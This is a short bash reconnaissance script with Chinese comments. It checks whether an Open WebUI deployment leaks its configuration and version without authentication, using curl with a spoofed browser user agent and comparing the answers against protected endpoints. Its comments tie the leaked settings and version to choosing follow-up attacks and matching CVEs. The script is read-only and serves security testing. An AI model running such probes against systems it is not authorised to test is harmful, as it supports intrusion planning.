#!/usr/bin/env bash
# Open WebUI 未鉴权配置/版本泄露 —— 只读侦察脚本
# 用法: bash open_webui_config_unauth_probe.sh https://ai.<env>.<region>.<brand>.pro
set -u
H="${1:?usage: $0 https://host}"
H="${H%/}"
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sk --noproxy '*' -m 15 -A "$UA" -H "Referer: $H/")

echo "== ① /api/config =="
CFG=$("${C[@]}" -w '\n%{http_code}' "$H/api/config")
CODE=$(printf '%s' "$CFG" | tail -n1); BODY=$(printf '%s' "$CFG" | sed '$d')
echo "HTTP $CODE"; echo "$BODY" | head -c 1200; echo
if [ "$CODE" = "200" ] && printf '%s' "$BODY" | grep -q '"version"'; then
  echo "[+] 未鉴权配置泄露成立"
else
  echo "[-] 未命中，尝试备用前缀"
  for p in /open-webui/api/config /api/v1/config; do
    c=$("${C[@]}" -o /dev/null -w '%{http_code}' "$H$p"); echo "  $p -> $c"
  done
fi

echo "== ② /api/version =="
"${C[@]}" -w '\n%{http_code}\n' "$H/api/version" | head -c 400; echo

echo "== ③ /health =="
"${C[@]}" -w '\n%{http_code}\n' "$H/health" | head -c 200; echo

echo "== ④ 对照：敏感 API 应 401 =="
for p in /api/v1/models /api/v1/users /api/v1/files; do
  printf '  %-18s -> ' "$p"; "${C[@]}" -o /dev/null -w '%{http_code}\n' "$H$p"
done

echo "== 判读 =="
echo "features.enable_signup / auth_trusted_header / enable_api_keys 决定后续打法；"
echo "oauth.providers 暴露外部 IdP；版本用于匹配 CVE。"
echo "若 /api/config 200 但 /api/v1/models 401 ⇒ 仅信息泄露，不要声称可未授权读数据。"
